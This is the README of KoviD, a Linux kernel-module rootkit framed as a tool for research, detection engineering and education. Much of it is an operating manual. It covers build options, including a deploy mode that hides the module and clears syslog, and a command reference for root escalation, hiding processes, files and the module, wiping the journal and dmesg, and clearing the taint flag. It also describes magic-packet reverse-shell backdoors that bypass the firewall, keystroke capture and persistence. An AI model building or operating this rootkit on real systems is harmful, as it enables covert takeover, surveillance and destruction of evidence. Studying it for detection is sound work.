<div align="center">
  <img src="docs/images/logo/kvlogo.jpeg" alt="KoviD Logo" width="360" />
</div>

<h1 align="center">KoviD</h1>

<p align="center"><strong>Kernel Offensive Vulnerabilities Investigation &amp; Defense</strong><br>
An open-source Linux Loadable Kernel Module (LKM) rootkit for security research, detection engineering and education.</p>

<p align="center">
  <a href="LICENSE"><img src="https://img.shields.io/badge/license-BSD--3--Clause-blue.svg" alt="License"></a>
  <img src="https://img.shields.io/badge/kernel-4.18%20%E2%80%93%206.x-lightgrey.svg" alt="Kernel versions">
  <img src="https://img.shields.io/badge/arch-x86__64-orange.svg" alt="Architecture">
</p>

---

> [!WARNING]
> **Educational and defensive security research only.**
> KoviD is a rootkit. Do not use it on any system you do not own or lack explicit written
> permission to test. Use it only in isolated lab environments (VMs, containers). Unauthorized
> use is illegal. The authors are not responsible for misuse or damage.

## What is KoviD

Rootkits in the wild are closed-source, which leaves defenders working from leaked samples
and incomplete analysis. KoviD provides a transparent, open implementation of kernel-level
concealment and access techniques so that researchers, system administrators and students
can study them, build detection for them, and test defensive tools against them.

KoviD is a research tool, not an operational offensive product.

## Features

| Technique | What KoviD does | Research / defense value |
|---|---|---|
| Module hiding | Removes the module from `/proc/modules`, sysfs and the kernel module tree; disguises kernel tainting | Allows testing module-listing integrity checks and memory forensics |
| File & directory hiding | Hooks `filldir`/`filldir64` to hide names by path or by basename anywhere | Exercises cross-view filesystem checks (`ls` vs `stat`, `/proc` vs raw reads) |
| Ftrace hooking | Intercepts functions and syscalls via ftrace | Demonstrates modern, stable kernel hooking and how to detect it |
| Hidden tasks | Hides processes and their children; hides them from `ps`, `who`, `w`, `lsmod`, sysrq-t | Provides a realistic target for process-enumeration anomalies |
| Log & audit evasion | Suppresses hidden-task entries in logs; blocks selected tracing files | Helps design tamper-resistant, centralized logging |
| Network hiding | Hides connections and backdoor traffic from `ss`, `netstat`, `tcpdump` (libpcap + `recvmsg`) | Enables network cross-verification and egress monitoring tests |
| Backdoors | Magic-packet triggers spawn Netcat, OpenSSL or Socat sessions; outgoing traffic bypasses local firewall rules | Models covert channels and firewall-evasion testing |
| Privilege escalation | `echo root > /proc/<PROCNAME>` grants root | Studies access-control bypass and detection |
| CPU accounting evasion | Hides CPU usage of hidden tasks | Tests resource-accounting and anomaly detection |
| TTY session logging | Captures keystrokes from SSH/FTP terminal sessions | Informs TTY security review and detection |
| BPF evasion | Evades detection tools that rely on BPF stack-trace inspection | Hardens BPF-based security monitoring |
| Taint clearing | Resets the kernel tainted flag after load | Shows the limits of taint-based integrity checks |
| Base address lookup | Returns the ELF `vm_start` for a PID without `/proc/<pid>/maps` | Informs ASLR bypass analysis and memory-integrity checks |
| Persistence | Sample persistence via [Volundr](volundr/) (suggested, not required) | Studies boot-time persistence and how to detect it |

## Requirements

- Linux kernel **4.18 – 6.x** with matching kernel headers (`/lib/modules/$(uname -r)/build`)
- `x86_64`
- `gcc`, `make`, `ld`, `as`, `nm`, `uuidgen`
- `clang` + `libbpf`/`libelf`/`libz` only for the optional eBPF helper (`make build-ebpf`)

### Tested kernels

| Kernel | Distribution | Compiler |
|---|---|---|
| 6.8.0-52-generic | Ubuntu 22.04 | gcc-12 |
| 5.19.0-41-generic | Ubuntu 22.04 | gcc |
| 5.15.0-43-generic | Ubuntu 22.04 | gcc-11 |
| 5.8.0-55-generic | Ubuntu 20.10 | gcc-10 |
| 5.4.0-89-generic | Ubuntu 18.04.5 | gcc-7 |
| 4.19.0-18-amd64 | Debian 10 | gcc-8 |
| 4.18.0-240.22.1.el8_3 | CentOS 8.3 | gcc-8 |

## Build

`PROCNAME` is required and becomes `/proc/<PROCNAME>`; choose a name that cannot be guessed.

```bash
make PROCNAME=<procname>
```

The build prints the generated keys and usage commands. Save them — **the keys are regenerated
on every `make` invocation** (unless `TEST_ENV=1`), so the printed keys only match the module
built by that command.

```text
Cryptographic Keys (save these!):
  Backdoor KEY: ...
  Unhide KEY: ...
  Proc toggle KEY: ...
```

### Build options

| Variable | Default | Description |
|---|---|---|
| `PROCNAME` | *(required)* | Name of the `/proc/<name>` interface |
| `OBJNAME` | `kovid` | Module name (`kovid.ko`) |
| `DEPLOY` | _(unset)_ | Release build: disables debug logging and syslog ring buffer, hides the module at load and clears syslog |
| `TEST_ENV` | _(unset)_ | Fixed keys and `PRCTIMEOUT=120` for the test suite |
| `PRCTIMEOUT` | `1200` | Seconds before the `/proc` interface removes itself after the last command |
| `OBFUSCATE` | _(unset)_ | Obfuscation build using `gcc-12` — see [docs/ObfuscateKoviD.md](docs/ObfuscateKoviD.md) |
| `DISABLE_TASK_VIEW_HOOKS` | _(unset)_ | Compile out the `sys_sysinfo`, `sched_show_task` and `print_task` hooks that hide tasks from `sysinfo` and sysrq-t |

### Make targets

| Target | Description |
|---|---|
| `all` | Build `kovid.ko` |
| `build-ebpf` | Build the eBPF helper (`tools/ebpf/ebpf-kovid`) |
| `install-ebpf` | Build and install the eBPF helper under `/usr/bin/<key>/` |
| `persist` | Assemble the persistence payload used by Volundr |
| `strip` | Strip debug symbols from `kovid.ko` |
| `clang-format` | Format `src/*` and `tools/ebpf/*` with `clang-format-18` |
| `reset-auto` | Reset auto-generated keys in source files |
| `clean` | Reset auto keys and clean kernel build artifacts |
| `tags` | Generate ctags |

### Docker build

A `Dockerfile` is provided for building against a specific Ubuntu kernel:

```bash
docker build --build-arg BASE_UBUNTU_VERSION=20.04 \
             --build-arg UBUNTU_KERNEL_VERSION=5.15.0-43-generic \
             -t kovid-builder .
```

## Quick start

```bash
# Load (DEBUG build: module stays visible until hide-lkm)
sudo insmod ./kovid.ko

# Toggle the /proc UI on/off with the Proc toggle KEY from the build output
rm -f <Proc toggle KEY>

# /proc/<PROCNAME> now exists for PRCTIMEOUT seconds (timer resets on each command)

# Command status output is off by default; enable it
echo output-enable > /proc/<PROCNAME> && cat /proc/<PROCNAME>
# 1

# Examples
echo root > /proc/<PROCNAME> && cat /proc/<PROCNAME>     # escalate to root -> 0
echo <PID> > /proc/<PROCNAME>                             # hide a task -> 0
echo hide-file=/tmp/secret > /proc/<PROCNAME> && cat /proc/<PROCNAME>

sudo rmmod kovid
```

The `/proc` interface removes itself when the timeout expires; run the `rm -f <key>` command
again to re-enable it. With output enabled, commands queue a status code (0 on success) which
is returned by the next `cat`. `echo output-disable > /proc/<PROCNAME>` turns it off again.

In `DEPLOY=1` builds the module hides itself on load; use `echo unhide-lkm=<Unhide KEY>` to
restore it before `rmmod`.

## Command reference

All commands are written to `/proc/<PROCNAME>` as text: `echo '<command>' > /proc/<PROCNAME>`.
The table below is the complete reference for this branch; use `cat /proc/<PROCNAME>` to read
output.

### Files and directories

| Command | Description |
|---|---|
| `hide-file=<path>` | Hide a file by path |
| `hide-directory=<path>` | Hide a directory by path |
| `hide-file-anywhere=<name>` | Hide a file or directory by name, in any location |
| `unhide-file=<name>` | Unhide a file |
| `unhide-directory=<name>` | Unhide a directory |
| `list-hidden-files` | List active hidden files and directories |

### Tasks and network

| Command | Description |
|---|---|
| `<PID>` | Hide a task (numeric PID alone) |
| `hide-task-backdoor=<PID>` | Hide a task and its backdoor connection |
| `rename-task=<PID,newname>` | Rename a running task or thread |
| `signal-task-stop=<PID>` | Send `SIGSTOP` to a hidden task |
| `signal-task-cont=<PID>` | Send `SIGCONT` to a hidden task |
| `signal-task-kill=<PID>` | Send `SIGKILL` to a hidden task |
| `list-hidden-tasks` | List active hidden tasks |
| `list-all-tasks` | Log all tasks to `dmesg` (DEBUG builds) |
| `list-backdoor` | List active backdoor connections |

### Module

| Command | Description |
|---|---|
| `hide-lkm` | Hide the KoviD module |
| `unhide-lkm=<KEY>` | Unhide the KoviD module (Unhide KEY from build output) |

### Miscellaneous

| Command | Description |
|---|---|
| `root` | Escalate the calling task to root |
| `base-address=<PID>` | Return the ELF `vm_start` of a running task |
| `journal-flush` | Flush the systemd journal |
| `syslog-clear` | Clear the kernel ring buffer (`dmesg`) |
| `taint-clear` | Clear the kernel tainted flag |
| `output-enable` | Enable command status output (returns 1) |
| `output-disable` | Disable command status output (returns 0) |

### Debug commands (DEBUG builds only)

| Command | Description |
|---|---|
| `get-bdkey` | Return the backdoor key |
| `get-unhidekey` | Return the module unhide key |
| `bin-test` | Queue a test binary payload (used by the native test suite) |

## Backdoors

Magic-packet triggers and the matching listeners are documented in
[scripts/bdclient.sh](scripts/bdclient.sh):

| Port | Session |
|---|---|
| 80 | Netcat |
| 443 | OpenSSL (`s_client`/`s_server`) |
| 444 | Socat (`OPENSSL:<ip>:<port>`) |
| 445 | Socat with tty output |

A connection is triggered by sending a TCP packet with `FIN,URG,ACK` flags to the port above
from the source port that the reverse session should connect back to. Outgoing packets from
the backdoor bypass local netfilter rules.

## Persistence

Persistence is provided as an example through [Volundr](volundr/) (`make persist` builds the
payload). Any other persistence mechanism can be used; Volundr is a suggestion, not a
requirement.

## Testing

The test suite is driven by CMake and lit; see [docs/TestFeatures.md](docs/TestFeatures.md).

```bash
make PROCNAME="myprocname" TEST_ENV=1
mkdir -p build && cd build
cmake ../ -DCMAKE_C_COMPILER=gcc -DLLVM_DIR=/usr/lib/llvm-18/cmake
make            # copies kovid.ko into the build directory
make check-kovid
```

`TEST_ENV=1` uses fixed keys (`2`, `3`, `deadbeef`, ...) and `PRCTIMEOUT=120`. Native tests
need root and load the module; run them on a disposable VM.

## Documentation

| Document | Contents |
|---|---|
| [docs/UserGuide.md](docs/UserGuide.md) | Step-by-step build and load walkthrough |
| [docs/Cheatsheet-UI-interface.md](docs/Cheatsheet-UI-interface.md) | `/proc` UI cheat sheet |
| [docs/ObfuscateKoviD.md](docs/ObfuscateKoviD.md) | Obfuscation build |
| [docs/TestFeatures.md](docs/TestFeatures.md) | Test environment and suites |
| [docs/ReleaseProcess.md](docs/ReleaseProcess.md) | Release checklist |

## Research and influence

KoviD is referenced by papers, talks and tools in the Linux security community:

- [Phrack #71](http://phrack.org/issues/71/12.html#article) — g1inko works through challenges posed by KoviD
- [Black Hat Arsenal 2025](https://www.youtube.com/watch?v=FKcX-6jReAc) — wetw0rk's [Sickle](https://github.com/wetw0rk/Sickle) payload framework deploys KoviD without touching disk
- [Sandfly Security](https://sandflysecurity.com/blog/sandfly-5-3-1-new-license-tiers-and-selinux-support) — agentless Linux rootkit detection
- [Thalium](https://blog.thalium.re/posts/linux-kernel-rust-module-for-rootkit-detection/) — Linux kernel Rust module for rootkit detection
- [Université de Bordeaux](https://mastercsi.labri.fr/wp-content/uploads/2025/03/Kovid_Rootkit-Charbonnier_Raphel.pdf) — master's case study by Charbonnier Elouan and Raphel Elsa
- [Bloo](https://bloo.io/blog/inside-kovid-the-stealthy-linux-kernel-rootkit-threat) — "Inside KoviD: The Stealthy Linux Kernel Rootkit Threat"

Projects that drew inspiration from KoviD or reuse techniques from it:

- [blackbox-ave](https://github.com/Yuragy/blackbox-ave)
- [basilisk rootkit](https://github.com/lil-skelly/basilisk)
- [Singularity rootkit](https://github.com/MatheuZSecurity/Singularity)

The APT Down leak contains a rootkit that appears to reuse KoviD's sysfs hide/unhide
implementation and helpers: [ENKI analysis](https://www.enki.co.kr/en/media-center/blog/in-depth-analysis-of-the-apt-down-the-north-korea-files-leak) ·
[APT Down — The North Korea Files (Phrack #72)](https://phrack.org/issues/72/7_md).

## Contributing

Improvements to detection, documentation, kernel compatibility and code clarity are welcome —
see [CONTRIBUTING.md](CONTRIBUTING.md). Run `make clang-format` before opening a pull request
and make sure the test suite passes.

## License

Released under the [BSD 3-Clause License](LICENSE). The kernel module declares
`Dual BSD/GPL` so it can use GPL-only kernel symbols.
